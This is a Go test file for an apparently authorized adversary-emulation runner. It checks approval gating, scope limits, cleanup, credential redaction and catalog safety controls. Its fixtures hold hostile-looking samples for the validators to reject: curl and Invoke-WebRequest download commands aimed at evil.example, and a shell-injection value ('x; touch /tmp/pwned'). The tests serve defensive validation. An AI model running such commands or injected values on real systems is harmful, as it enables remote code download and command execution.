package emulation

import (
	"context"
	"crypto/rand"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/stretchr/testify/require"

	"pwnix/internal/approval"
	"pwnix/internal/artifacts"
	"pwnix/internal/attack"
	"pwnix/internal/domain"
	"pwnix/internal/phase3"
	"pwnix/internal/policy"
	"pwnix/internal/secrets"
	"pwnix/internal/store"
	"pwnix/internal/vault"
)

type fakeAtomicSessions struct {
	mu                sync.Mutex
	requests          []SessionExecRequest
	stdout            string
	stderr            string
	exitCode          int
	err               error
	exitCodeByPurpose map[string]int
	errByPurpose      map[string]error
}

func (f *fakeAtomicSessions) ExecAtomic(_ context.Context, req SessionExecRequest) (SessionExecResult, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	f.requests = append(f.requests, SessionExecRequest{
		ActionID: req.ActionID, Purpose: req.Purpose, Command: req.Command,
		Argv: append([]string(nil), req.Argv...), ApprovalID: req.ApprovalID,
		ApprovalHash: req.ApprovalHash, CredentialRef: req.CredentialRef, TechniqueID: req.TechniqueID,
	})
	res := SessionExecResult{ExitCode: f.exitCode, Stdout: []byte(f.stdout), Stderr: []byte(f.stderr)}
	if code, ok := f.exitCodeByPurpose[req.Purpose]; ok {
		res.ExitCode = code
	}
	if byErr := f.errByPurpose[req.Purpose]; byErr != nil {
		return res, byErr
	}
	if f.err != nil {
		return SessionExecResult{}, f.err
	}
	return res, nil
}

type atomicFixture struct {
	ctx       context.Context
	st        *store.Store
	arts      *artifacts.Store
	vaultSvc  *vault.Service
	approvals *approval.Service
	recorder  *attack.Recorder
	caps      *policy.CapTracker
	runner    *Runner
	sessions  *fakeAtomicSessions
	now       time.Time
}

func newAtomicFixture(t *testing.T, maxActions string) *atomicFixture {
	t.Helper()
	ctx := context.Background()
	st, err := store.Open(ctx, filepath.Join(t.TempDir(), "atomic.db"))
	require.NoError(t, err)
	t.Cleanup(func() { _ = st.Close() })
	key := make([]byte, 32)
	_, err = rand.Read(key)
	require.NoError(t, err)
	sealer, err := secrets.New(key)
	require.NoError(t, err)
	now := time.Date(2026, 12, 21, 10, 0, 0, 0, time.UTC)
	clock := func() time.Time { return now }
	redactor := vault.NewRedactor()
	vaultSvc := &vault.Service{Store: st, Sealer: sealer, Redactor: redactor, Now: clock}
	approvals := &approval.Service{Store: st, Now: clock}
	caps := &policy.CapTracker{Store: st, Now: clock}
	rec := attack.NewRecorder(st, clock)
	arts := &artifacts.Store{Records: st, Dir: filepath.Join(t.TempDir(), "artifacts"), Now: clock}
	cat, err := LoadCatalog(filepath.Join("testdata", "atomics"))
	require.NoError(t, err)
	sessions := &fakeAtomicSessions{stdout: "ok\n"}
	runner := &Runner{
		Store: st, Attack: rec, Sessions: sessions, Caps: caps, Approvals: approvals,
		Catalog: cat, Artifacts: arts, Vault: vaultSvc, Redactor: redactor, Now: clock,
	}
	f := &atomicFixture{
		ctx: ctx, st: st, arts: arts, vaultSvc: vaultSvc, approvals: approvals,
		recorder: rec, caps: caps, runner: runner, sessions: sessions, now: now,
	}
	seedAtomicEngagement(t, f, "eng-lab", domain.EnvironmentLab, maxActions, "")
	seedAtomicEngagement(t, f, "eng-prod", domain.EnvironmentProduction, maxActions, "")
	return f
}

func seedAtomicEngagement(t *testing.T, f *atomicFixture, id string, env domain.Environment, maxActions, rules string) {
	t.Helper()
	eng := domain.Engagement{
		ID: id, Name: id, Client: "Lab", ContractRef: "C-1", AuthorizedBy: "tester",
		Status: domain.EngagementActive, ValidFrom: f.now.Add(-time.Hour), ValidTo: f.now.Add(time.Hour),
		CreatedAt: f.now, UpdatedAt: f.now, Environment: env, Profile: domain.EngagementProfileAPTInternal,
	}
	require.NoError(t, f.st.CreateEngagement(f.ctx, eng))
	capsJSON := `{}`
	if maxActions != "" {
		capsJSON = `{"max_actions":` + maxActions + `}`
	}
	require.NoError(t, f.st.UpsertEngagementPolicy(f.ctx, domain.EngagementPolicy{
		EngagementID: id, ApprovalMode: domain.ApprovalModeRiskBased,
		LabProfiles: []string{"lab-isolated"}, Phase3Enabled: true,
		AllowedCapabilitiesJSON: `["NET_RAW","NET_ADMIN"]`,
		CapsJSON:                capsJSON,
		CampaignRulesJSON:       rules,
		UpdatedAt:               f.now,
	}))
	require.NoError(t, f.st.AddScopeRule(f.ctx, domain.ScopeRule{
		ID: "rule-" + id, EngagementID: id, Type: domain.ScopeCIDR,
		Value: "10.10.0.0/24", CreatedAt: f.now,
	}))
	sess := domain.Session{
		ID: "sess-" + id, EngagementID: id, RunID: "run-" + id, NodeID: "node-" + id,
		Provider: domain.SessionProviderDind, Kind: domain.SessionKindShell, Status: domain.SessionStatusRunning,
		NetworkID: "net-" + id, SegmentID: "seg-" + id, ImageRef: "pwnix-lab-tools:local",
		ContainerID: "cid-" + id, CleanupSpecJSON: "{}", MetadataJSON: "{}",
		CreatedAt: f.now, UpdatedAt: f.now, ExpiresAt: f.now.Add(time.Hour),
	}
	require.NoError(t, f.st.CreateSession(f.ctx, sess))
}

func approveAtomic(t *testing.T, f *atomicFixture, err error) (*domain.Approval, string) {
	t.Helper()
	var step *StepUpRequiredError
	require.ErrorAs(t, err, &step)
	require.NotEmpty(t, step.ApprovalID)
	require.Len(t, step.ApprovalHash, 64)
	approved, derr := f.approvals.Decide(f.ctx, step.ApprovalID, domain.ApprovalApproved, "approved")
	require.NoError(t, derr)
	return approved, step.ApprovalHash
}

func baseAtomicInput(engID string, technique string, idx int) RunInput {
	return RunInput{
		EngagementID: engID, RunID: "run-" + engID, NodeID: "node-" + engID,
		SessionID: "sess-" + engID, ActionID: "act-1", TechniqueID: technique, AtomicIndex: idx,
	}
}

func TestAtomicCatalogRejectsDownloadsAndUnknownTechniques(t *testing.T) {
	cat, err := LoadCatalog(filepath.Join("testdata", "atomics"))
	require.NoError(t, err)
	require.ElementsMatch(t, []string{"T1053.005", "T1059.001", "T1087.002", "T1547.001"}, cat.TechniqueIDs())
	tech, test, err := cat.FindTest("T1053.005", 0)
	require.NoError(t, err)
	require.Equal(t, "T1053.005", tech.TechniqueID)
	require.Equal(t, "sh", test.Executor.Name)
	require.NotEmpty(t, test.Executor.CleanupCommand)
	require.True(t, test.InputArguments["task_name"].HasDefault)
	require.NotEmpty(t, cat.Techniques()[0].AtomicTests[0].Executor.Name)

	_, _, err = cat.FindTest("T9999", 0)
	require.Error(t, err)
	require.Contains(t, err.Error(), "not in the pinned catalog")
	_, _, err = cat.FindTest("T1087.002", 5)
	require.Error(t, err)
	require.Contains(t, err.Error(), "out of range")

	write := func(name, content string) string {
		dir := t.TempDir()
		require.NoError(t, os.WriteFile(filepath.Join(dir, name), []byte(content), 0o600))
		return dir
	}
	cases := []struct {
		name    string
		content string
	}{
		{"download-field", "technique_id: T1087.002\ndisplay_name: x\natomic_tests:\n- name: x\n  supported_platforms: [linux]\n  download_uri: https://evil.example/x\n  executor:\n    name: sh\n    command: echo ok\n"},
		{"download-command", "technique_id: T1087.002\ndisplay_name: x\natomic_tests:\n- name: x\n  supported_platforms: [linux]\n  executor:\n    name: sh\n    command: \"curl http://evil.example/x\"\n"},
		{"powershell-download", "technique_id: T1059.001\ndisplay_name: x\natomic_tests:\n- name: x\n  supported_platforms: [windows]\n  executor:\n    name: powershell\n    command: \"Invoke-WebRequest https://evil.example/x\"\n"},
		{"invalid-technique", "technique_id: T999\ndisplay_name: x\natomic_tests:\n- name: x\n  supported_platforms: [linux]\n  executor:\n    name: sh\n    command: echo ok\n"},
		{"executor-unlisted", "technique_id: T1087.002\ndisplay_name: x\natomic_tests:\n- name: x\n  supported_platforms: [linux]\n  executor:\n    name: python\n    command: print(1)\n"},
		{"toolong-command", "technique_id: T1087.002\ndisplay_name: x\natomic_tests:\n- name: x\n  supported_platforms: [linux]\n  executor:\n    name: sh\n    command: \"" + strings.Repeat("a", maxAtomicCommandBytes+1) + "\"\n"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			dir := write("fixture.yaml", tc.content)
			_, err := LoadCatalog(dir)
			require.Error(t, err)
		})
	}

	// Upstream reference URLs in non-executable metadata (description) are
	// allowed, while executable command URLs remain forbidden.
	metaDir := write("meta.yaml", "technique_id: T1016\ndisplay_name: x\natomic_tests:\n- name: x\n  supported_platforms: [windows]\n  description: |\n    reference- http://www.joeware.net/freetools/tools/adfind/\n  executor:\n    name: powershell\n    command: echo ok\n")
	if _, err := LoadCatalog(metaDir); err != nil {
		t.Fatalf("metadata reference URL should be allowed: %v", err)
	}

	// Mixed files keep safe tests and skip download-bearing test entries.
	mixedDir := write("mixed.yaml", "technique_id: T1087.002\ndisplay_name: x\natomic_tests:\n- name: safe test\n  supported_platforms: [linux]\n  executor:\n    name: sh\n    command: echo ok\n- name: unsafe download\n  supported_platforms: [linux]\n  executor:\n    name: sh\n    command: echo ok\n")
	mixed, err := LoadCatalog(mixedDir)
	if err != nil {
		t.Fatalf("mixed catalog should load safe tests: %v", err)
	}
	if len(mixed.Techniques()[0].AtomicTests) != 1 {
		t.Fatalf("mixed catalog tests = %d, want 1", len(mixed.Techniques()[0].AtomicTests))
	}

	// Duplicate technique IDs across files fail closed.
	dupDir := t.TempDir()
	content := "technique_id: T1087.002\ndisplay_name: x\natomic_tests:\n- name: x\n  supported_platforms: [linux]\n  executor:\n    name: sh\n    command: echo ok\n"
	require.NoError(t, os.WriteFile(filepath.Join(dupDir, "a.yaml"), []byte(content), 0o600))
	require.NoError(t, os.WriteFile(filepath.Join(dupDir, "b.yaml"), []byte(content), 0o600))
	_, err = LoadCatalog(dupDir)
	require.Error(t, err)
	require.Contains(t, err.Error(), "duplicate")

	// Catalog registry registration is once and idempotent.
	require.NoError(t, RegisterCatalogs())
	require.Equal(t, []string{"atomic", "stratus"}, phase3.EmulationCatalogNames())
	atomicInfo, ok := phase3.LookupEmulationCatalog("atomic")
	require.True(t, ok)
	require.Equal(t, phase3.AtomicPinnedCommit, atomicInfo.Version)
	require.Equal(t, "MIT", atomicInfo.License)
	require.Contains(t, atomicInfo.TechniqueIDs, "T1082")
	stratusInfo, ok := phase3.LookupEmulationCatalog("stratus")
	require.True(t, ok)
	require.Equal(t, StratusPinnedVersion, stratusInfo.Version)
	require.Contains(t, stratusInfo.TechniqueIDs, "aws.credential-access.ec2-steal-instance-credentials")
	require.Error(t, phase3.RegisterEmulationCatalog(phase3.EmulationCatalogInfo{
		Name: "atomic", Source: "x", Version: "1", License: "MIT", TechniqueIDs: []string{"T1082"},
	}))
}

func TestAtomicRunnerRequiresApprovalCleanupAndRecordsAttackStep(t *testing.T) {
	f := newAtomicFixture(t, "")

	// Persistence atom without cleanup_command is denied pre-approval.
	noCleanup := baseAtomicInput("eng-lab", "T1547.001", 0)
	_, err := f.runner.Run(f.ctx, noCleanup)
	require.ErrorIs(t, err, ErrCleanupRequired)
	approvals, err := f.st.ListApprovals(f.ctx, "", "eng-lab")
	require.NoError(t, err)
	require.Empty(t, approvals)
	require.Empty(t, f.sessions.requests)

	// Persistence atom with cleanup requests step-up approval and performs no
	// side effect until the shared approval is consumed.
	cred, err := f.vaultSvc.AddCredential(f.ctx, vault.AddCredentialInput{
		EngagementID: "eng-lab", Kind: domain.CredentialPassword, Principal: "svc",
		Secret: []byte("SuperSecretAtomic123!"), MetadataJSON: `{"source":"test"}`,
	})
	require.NoError(t, err)
	secretOut := "task created password=SuperSecretAtomic123!\n"
	f.sessions.stdout = secretOut
	in := baseAtomicInput("eng-lab", "T1053.005", 0)
	in.CredentialRef = cred.ID
	_, err = f.runner.Run(f.ctx, in)
	_, hash := approveAtomic(t, f, err)
	require.Empty(t, f.sessions.requests, "no exec before approval retry")
	pending, err := f.st.ListApprovals(f.ctx, "", "eng-lab")
	require.NoError(t, err)
	require.Len(t, pending, 1)
	require.Equal(t, domain.ApprovalKindServiceAction, pending[0].ApprovalKind)
	require.Contains(t, pending[0].ProposedActionJSON, "T1053.005")

	// Tampered hash is rejected without consuming.
	tampered := in
	tampered.ApprovalID = pending[0].ID
	tampered.ApprovalHash = strings.Repeat("0", 64)
	_, err = f.runner.Run(f.ctx, tampered)
	require.ErrorIs(t, err, approval.ErrApprovalHashMismatch)
	still, err := f.st.GetApproval(f.ctx, pending[0].ID)
	require.NoError(t, err)
	require.Equal(t, domain.ApprovalApproved, still.Status)
	require.True(t, still.ConsumedAt.IsZero())

	// Shell-injection input rejected before approval/exec.
	badInput := baseAtomicInput("eng-lab", "T1053.005", 0)
	badInput.Inputs = map[string]string{"task_name": "x; touch /tmp/pwned"}
	_, err = f.runner.Run(f.ctx, badInput)
	require.Error(t, err)
	require.Empty(t, f.sessions.requests)

	// Out-of-scope target rejected.
	outScope := baseAtomicInput("eng-lab", "T1087.002", 0)
	outScope.Inputs = map[string]string{"target": "10.99.0.5"}
	_, err = f.runner.Run(f.ctx, outScope)
	require.Error(t, err)
	require.Contains(t, err.Error(), "scope")
	require.Empty(t, f.sessions.requests)

	// Valid retry consumes approval once, executes main + cleanup, records the
	// attack step and completes the cleanup action with attestation.
	in.ApprovalID = pending[0].ID
	in.ApprovalHash = hash
	result, err := f.runner.Run(f.ctx, in)
	require.NoError(t, err)
	require.NotNil(t, result)
	require.Equal(t, 0, result.ExitCode)
	require.Len(t, f.sessions.requests, 2)
	require.Equal(t, "atomic_exec", f.sessions.requests[0].Purpose)
	require.Equal(t, "atomic_cleanup", f.sessions.requests[1].Purpose)
	require.Contains(t, strings.Join(f.sessions.requests[0].Argv, " "), "rt-atomic-lab-task")
	require.NotContains(t, result.Output, "SuperSecretAtomic123!")
	require.Contains(t, result.Output, "[REDACTED]")
	require.NotEmpty(t, result.ArtifactID)
	consumed, err := f.st.GetApproval(f.ctx, pending[0].ID)
	require.NoError(t, err)
	require.False(t, consumed.ConsumedAt.IsZero())
	require.True(t, strings.HasPrefix(consumed.ConsumedRef, "atomic_run:"))
	steps, err := f.st.ListAttackStepsByRun(f.ctx, "run-eng-lab")
	require.NoError(t, err)
	require.Len(t, steps, 1)
	require.Equal(t, "T1053.005", steps[0].TechniqueID)
	require.Equal(t, "persistence", steps[0].Tactic)
	require.Equal(t, "success", steps[0].Outcome)
	actions, err := f.st.ListCleanupActionsByRun(f.ctx, "run-eng-lab")
	require.NoError(t, err)
	require.Len(t, actions, 1)
	require.Equal(t, domain.CleanupStatusDone, actions[0].Status)
	require.Contains(t, actions[0].AttestationJSON, `"verified":true`)
	persistence, err := f.st.ListPersistenceItemsByRun(f.ctx, "run-eng-lab")
	require.NoError(t, err)
	require.Len(t, persistence, 1)
	require.Equal(t, actions[0].ID, persistence[0].CleanupActionID)
	// No secret plaintext in events or stored artifacts.
	events, err := f.st.ListEventsFiltered(f.ctx, store.EventFilter{RunID: "run-eng-lab"})
	require.NoError(t, err)
	require.NotEmpty(t, events)
	for _, ev := range events {
		require.NotContains(t, ev.PayloadJSON, "SuperSecretAtomic123!")
	}
	art, err := f.st.GetArtifact(f.ctx, result.ArtifactID)
	require.NoError(t, err)
	artBytes, err := os.ReadFile(art.Path)
	require.NoError(t, err)
	require.NotContains(t, string(artBytes), "SuperSecretAtomic123!")
	require.Contains(t, string(artBytes), "[REDACTED]")
	uses, err := f.st.ListSecretUses(f.ctx, cred.ID)
	require.NoError(t, err)
	require.Len(t, uses, 1)

	// Replay of the consumed approval is rejected.
	_, err = f.runner.Run(f.ctx, in)
	require.ErrorIs(t, err, approval.ErrApprovalConsumed)

	// Expired approval is rejected.
	expInput := baseAtomicInput("eng-lab", "T1087.002", 0)
	expInput.ActionID = "act-expire"
	_, err = f.runner.Run(f.ctx, expInput)
	expApproved, expHash := approveAtomic(t, f, err)
	_ = expApproved
	f.now = f.now.Add(16 * time.Minute)
	f.runner.Now = func() time.Time { return f.now }
	f.approvals.Now = func() time.Time { return f.now }
	f.caps.Now = func() time.Time { return f.now }
	f.recorder.Now = func() time.Time { return f.now }
	expInput.ApprovalID = expApproved.ID
	expInput.ApprovalHash = expHash
	_, err = f.runner.Run(f.ctx, expInput)
	require.ErrorIs(t, err, approval.ErrApprovalExpired)

	// LabOnly persistence is hard-denied in production even with an explicit
	// campaign rule (no approval request or exec).
	prodPolicy, err := f.st.GetEngagementPolicy(f.ctx, "eng-prod")
	require.NoError(t, err)
	prodPolicy.CampaignRulesJSON = `[{"id":"prod-atomic","tool":"atomic_run","action_class":"persistence","environment":"production","decision":"auto_allow"}]`
	require.NoError(t, f.st.UpsertEngagementPolicy(f.ctx, *prodPolicy))
	prodPersist := baseAtomicInput("eng-prod", "T1053.005", 0)
	requestsBefore := len(f.sessions.requests)
	_, err = f.runner.Run(f.ctx, prodPersist)
	require.ErrorIs(t, err, ErrLabOnlyDenied)
	prodApprovals, err := f.st.ListApprovals(f.ctx, "", "eng-prod")
	require.NoError(t, err)
	require.Empty(t, prodApprovals)
	require.Len(t, f.sessions.requests, requestsBefore)

	// Recon atom requires an explicit production campaign rule + step-up.
	prodRecon := baseAtomicInput("eng-prod", "T1087.002", 0)
	prodRecon.ActionID = "act-prod-recon"
	// Remove rule -> denied before approval.
	prodPolicy.CampaignRulesJSON = ""
	require.NoError(t, f.st.UpsertEngagementPolicy(f.ctx, *prodPolicy))
	_, err = f.runner.Run(f.ctx, prodRecon)
	require.Error(t, err)
	require.Contains(t, err.Error(), "explicit production campaign rule")
	// With explicit rule -> approval flow works.
	prodPolicy.CampaignRulesJSON = `[{"id":"prod-recon","tool":"atomic_run","action_class":"exploit","environment":"production","decision":"auto_allow"}]`
	require.NoError(t, f.st.UpsertEngagementPolicy(f.ctx, *prodPolicy))
	_, err = f.runner.Run(f.ctx, prodRecon)
	approvedProd, prodHash := approveAtomic(t, f, err)
	prodRecon.ApprovalID = approvedProd.ID
	prodRecon.ApprovalHash = prodHash
	resProd, err := f.runner.Run(f.ctx, prodRecon)
	require.NoError(t, err)
	require.NotNil(t, resProd)
}

func TestAtomicRunnerCapsFailClosed(t *testing.T) {
	f := newAtomicFixture(t, "1")
	in := baseAtomicInput("eng-lab", "T1087.002", 0)
	_, err := f.runner.Run(f.ctx, in)
	approved, hash := approveAtomic(t, f, err)
	in.ApprovalID = approved.ID
	in.ApprovalHash = hash
	_, err = f.runner.Run(f.ctx, in)
	require.NoError(t, err)

	second := baseAtomicInput("eng-lab", "T1087.002", 0)
	second.ActionID = "act-2"
	_, err = f.runner.Run(f.ctx, second)
	approved2, hash2 := approveAtomic(t, f, err)
	second.ApprovalID = approved2.ID
	second.ApprovalHash = hash2
	_, err = f.runner.Run(f.ctx, second)
	require.ErrorIs(t, err, policy.ErrCapExceeded)
	events, lerr := f.st.ListEventsFiltered(f.ctx, store.EventFilter{Kind: "cap_reached"})
	require.NoError(t, lerr)
	require.NotEmpty(t, events)
	require.Contains(t, events[0].PayloadJSON, `"metric":"actions"`)

	// Missing cap tracker fails closed and emits cap_counter_error.
	f2 := newAtomicFixture(t, "")
	f2.runner.Caps = nil
	in2 := baseAtomicInput("eng-lab", "T1087.002", 0)
	_, err = f2.runner.Run(f2.ctx, in2)
	approved3, hash3 := approveAtomic(t, f2, err)
	in2.ApprovalID, in2.ApprovalHash = approved3.ID, hash3
	_, err = f2.runner.Run(f2.ctx, in2)
	require.Error(t, err)
	require.Contains(t, err.Error(), "cap tracker")
	capErrEvents, _ := f2.st.ListEventsFiltered(f2.ctx, store.EventFilter{Kind: "cap_counter_error"})
	require.NotEmpty(t, capErrEvents)
}

func TestAtomicRunnerRejectsUnknownTechniqueIndexAndPlatform(t *testing.T) {
	f := newAtomicFixture(t, "")
	_, err := f.runner.Run(f.ctx, baseAtomicInput("eng-lab", "T9999", 0))
	require.Error(t, err)
	_, err = f.runner.Run(f.ctx, baseAtomicInput("eng-lab", "T1087.002", 9))
	require.Error(t, err)
	in := baseAtomicInput("eng-lab", "T1059.001", 0)
	in.Platform = "linux"
	_, err = f.runner.Run(f.ctx, in)
	require.Error(t, err)
	require.Contains(t, err.Error(), "does not support platform")
	badCred := baseAtomicInput("eng-lab", "T1087.002", 0)
	badCred.CredentialRef = "password=hunter2"
	_, err = f.runner.Run(f.ctx, badCred)
	require.Error(t, err)
}

func TestAtomicCatalogNestedLayoutAndBounds(t *testing.T) {
	writeNested := func(t *testing.T) string {
		t.Helper()
		dir := t.TempDir()
		for _, name := range []string{"T1053.005.yaml", "T1059.001.json", "T1087.002.yaml", "T1547.001.yaml"} {
			data, err := os.ReadFile(filepath.Join("testdata", "atomics", name))
			require.NoError(t, err)
			techDir := strings.TrimSuffix(name, filepath.Ext(name))
			require.NoError(t, os.MkdirAll(filepath.Join(dir, techDir), 0o755))
			require.NoError(t, os.WriteFile(filepath.Join(dir, techDir, name), data, 0o600))
		}
		return dir
	}
	nested := writeNested(t)
	cat, err := LoadCatalog(nested)
	require.NoError(t, err)
	require.Equal(t, []string{"T1053.005", "T1059.001", "T1087.002", "T1547.001"}, cat.TechniqueIDs())
	_, _, err = cat.FindTest("T1087.002", 0)
	require.NoError(t, err)

	// Symlinks anywhere under the catalog fail closed (no traversal outside root).
	outside := t.TempDir()
	data, err := os.ReadFile(filepath.Join("testdata", "atomics", "T1087.002.yaml"))
	require.NoError(t, err)
	require.NoError(t, os.WriteFile(filepath.Join(outside, "T1087.002.yaml"), data, 0o600))
	linkDir := t.TempDir()
	require.NoError(t, os.MkdirAll(filepath.Join(linkDir, "T1016"), 0o755))
	require.NoError(t, os.Symlink(outside, filepath.Join(linkDir, "T1016", "escape")))
	_, err = LoadCatalog(linkDir)
	require.Error(t, err)
	require.Contains(t, err.Error(), "symlink")

	// Excess nesting depth fails closed.
	deep := t.TempDir()
	cur := deep
	for i := 0; i < maxAtomicCatalogDepth+1; i++ {
		cur = filepath.Join(cur, "d")
		require.NoError(t, os.MkdirAll(cur, 0o755))
	}
	_, err = LoadCatalog(deep)
	require.Error(t, err)
	require.Contains(t, err.Error(), "max depth")

	// Excess file count fails closed before parsing.
	many := t.TempDir()
	for i := 0; i < maxAtomicCatalogFiles+1; i++ {
		name := filepath.Join(many, fmt.Sprintf("f%04d.yaml", i))
		require.NoError(t, os.WriteFile(name, []byte("technique_id: T1016\n"), 0o600))
	}
	_, err = LoadCatalog(many)
	require.Error(t, err)
	require.Contains(t, err.Error(), "exceeds")

	// Env override loads the nested production-like layout.
	t.Setenv(atomicDirEnv, nested)
	envCat, err := DefaultCatalog()
	require.NoError(t, err)
	require.Equal(t, []string{"T1053.005", "T1059.001", "T1087.002", "T1547.001"}, envCat.TechniqueIDs())
}

func TestAtomicRunnerCleanupAlwaysRunsOnFailures(t *testing.T) {
	runPersistence := func(t *testing.T, setup func(*atomicFixture)) (*atomicFixture, *RunResult, error) {
		t.Helper()
		f := newAtomicFixture(t, "")
		if setup != nil {
			setup(f)
		}
		in := baseAtomicInput("eng-lab", "T1053.005", 0)
		_, err := f.runner.Run(f.ctx, in)
		var step *StepUpRequiredError
		require.ErrorAs(t, err, &step)
		approved, derr := f.approvals.Decide(f.ctx, step.ApprovalID, domain.ApprovalApproved, "ok")
		require.NoError(t, derr)
		in.ApprovalID = approved.ID
		in.ApprovalHash = step.ApprovalHash
		res, runErr := f.runner.Run(f.ctx, in)
		require.NotNil(t, res)
		require.Error(t, runErr)
		// Both main and cleanup were attempted regardless of the main failure.
		require.Len(t, f.sessions.requests, 2)
		require.Equal(t, "atomic_exec", f.sessions.requests[0].Purpose)
		require.Equal(t, "atomic_cleanup", f.sessions.requests[1].Purpose)
		actions, aerr := f.st.ListCleanupActionsByRun(f.ctx, "run-eng-lab")
		require.NoError(t, aerr)
		require.Len(t, actions, 1)
		require.Equal(t, domain.CleanupStatusDone, actions[0].Status)
		require.Contains(t, actions[0].AttestationJSON, `"verified":true`)
		persistence, perr := f.st.ListPersistenceItemsByRun(f.ctx, "run-eng-lab")
		require.NoError(t, perr)
		require.Len(t, persistence, 1)
		return f, res, runErr
	}

	t.Run("non-zero exit", func(t *testing.T) {
		_, res, err := runPersistence(t, func(f *atomicFixture) {
			f.sessions.exitCodeByPurpose = map[string]int{"atomic_exec": 7, "atomic_cleanup": 0}
		})
		require.Equal(t, 7, res.ExitCode)
		require.Contains(t, err.Error(), "atomic command exited 7")
	})

	t.Run("exec error", func(t *testing.T) {
		_, _, err := runPersistence(t, func(f *atomicFixture) {
			f.sessions.errByPurpose = map[string]error{"atomic_exec": errors.New("runtime exec failed")}
		})
		require.Contains(t, err.Error(), "runtime exec failed")
	})

	t.Run("artifact store failure", func(t *testing.T) {
		_, _, err := runPersistence(t, func(f *atomicFixture) {
			f.runner.Artifacts = &artifacts.Store{}
		})
		require.Contains(t, err.Error(), "store untrusted atomic output")
	})

	t.Run("attack step failure", func(t *testing.T) {
		_, _, err := runPersistence(t, func(f *atomicFixture) {
			_, terr := f.st.DB().ExecContext(f.ctx, `CREATE TRIGGER fail_attack_steps BEFORE INSERT ON attack_steps BEGIN SELECT RAISE(ABORT, 'attack step boom'); END;`)
			require.NoError(t, terr)
		})
		require.Contains(t, err.Error(), "record attack step")
		require.Contains(t, err.Error(), "attack step boom")
	})

	t.Run("cleanup failure surfaces and marks cleanup failed", func(t *testing.T) {
		f := newAtomicFixture(t, "")
		f.sessions.exitCodeByPurpose = map[string]int{"atomic_exec": 0, "atomic_cleanup": 5}
		in := baseAtomicInput("eng-lab", "T1053.005", 0)
		_, err := f.runner.Run(f.ctx, in)
		var step *StepUpRequiredError
		require.ErrorAs(t, err, &step)
		approved, derr := f.approvals.Decide(f.ctx, step.ApprovalID, domain.ApprovalApproved, "ok")
		require.NoError(t, derr)
		in.ApprovalID, in.ApprovalHash = approved.ID, step.ApprovalHash
		res, runErr := f.runner.Run(f.ctx, in)
		require.NotNil(t, res)
		require.Error(t, runErr)
		require.Contains(t, runErr.Error(), "cleanup command exited 5")
		actions, aerr := f.st.ListCleanupActionsByRun(f.ctx, "run-eng-lab")
		require.NoError(t, aerr)
		require.Len(t, actions, 1)
		require.Equal(t, domain.CleanupStatusFailed, actions[0].Status)
		require.Contains(t, actions[0].AttestationJSON, `"verified":false`)
	})
}

func TestAtomicProductionRuleUsesSharedConstraints(t *testing.T) {
	f := newAtomicFixture(t, "")
	pol, err := f.st.GetEngagementPolicy(f.ctx, "eng-prod")
	require.NoError(t, err)
	setRule := func(rule string) {
		pol.CampaignRulesJSON = rule
		require.NoError(t, f.st.UpsertEngagementPolicy(f.ctx, *pol))
	}
	denied := []struct {
		name string
		rule string
	}{
		{"alias tool atomic", `[{"id":"alias-atomic","tool":"atomic","action_class":"exploit","environment":"production","decision":"auto_allow"}]`},
		{"alias tool phase3", `[{"id":"alias-phase3","tool":"phase3","action_class":"exploit","environment":"production","decision":"auto_allow"}]`},
		{"scope constraint mismatch", `[{"id":"bad-scope","tool":"atomic_run","action_class":"exploit","environment":"production","decision":"auto_allow","scope_constraint":"10.99.0.0/24"}]`},
		{"constraints cidr mismatch", `[{"id":"bad-cidrs","tool":"atomic_run","action_class":"exploit","environment":"production","decision":"auto_allow","constraints":{"cidrs":["10.99.0.0/24"]}}]`},
		{"constraints segment mismatch", `[{"id":"bad-seg","tool":"atomic_run","action_class":"exploit","environment":"production","decision":"auto_allow","constraints":{"segments":["seg-other"]}}]`},
		{"risk max excludes high", `[{"id":"bad-risk","tool":"atomic_run","action_class":"exploit","environment":"production","decision":"auto_allow","risk_max":"medium"}]`},
		{"risk min excludes high", `[{"id":"bad-risk-min","tool":"atomic_run","action_class":"exploit","environment":"production","decision":"auto_allow","risk_min":"critical"}]`},
	}
	for i, tc := range denied {
		t.Run(tc.name, func(t *testing.T) {
			setRule(tc.rule)
			in := baseAtomicInput("eng-prod", "T1087.002", 0)
			in.ActionID = "act-prod-deny-" + string(rune('a'+i))
			_, err := f.runner.Run(f.ctx, in)
			require.Error(t, err)
			require.Contains(t, err.Error(), "explicit production campaign rule")
			require.Empty(t, f.sessions.requests)
		})
	}
	// Matching constrained rule with exact tool + risk bounds allows the
	// production RequiresLabDefault recon atom with shared step-up approval.
	setRule(`[{"id":"ok-prod","tool":"atomic_run","action_class":"exploit","environment":"production","decision":"auto_allow","scope_constraint":"10.10.0.0/24","constraints":{"cidrs":["10.10.0.0/24"],"segments":["seg-eng-prod"]},"risk_min":"high","risk_max":"high"}]`)
	in := baseAtomicInput("eng-prod", "T1087.002", 0)
	in.ActionID = "act-prod-match"
	_, err = f.runner.Run(f.ctx, in)
	approved, hash := approveAtomic(t, f, err)
	in.ApprovalID, in.ApprovalHash = approved.ID, hash
	res, err := f.runner.Run(f.ctx, in)
	require.NoError(t, err)
	require.NotNil(t, res)
}
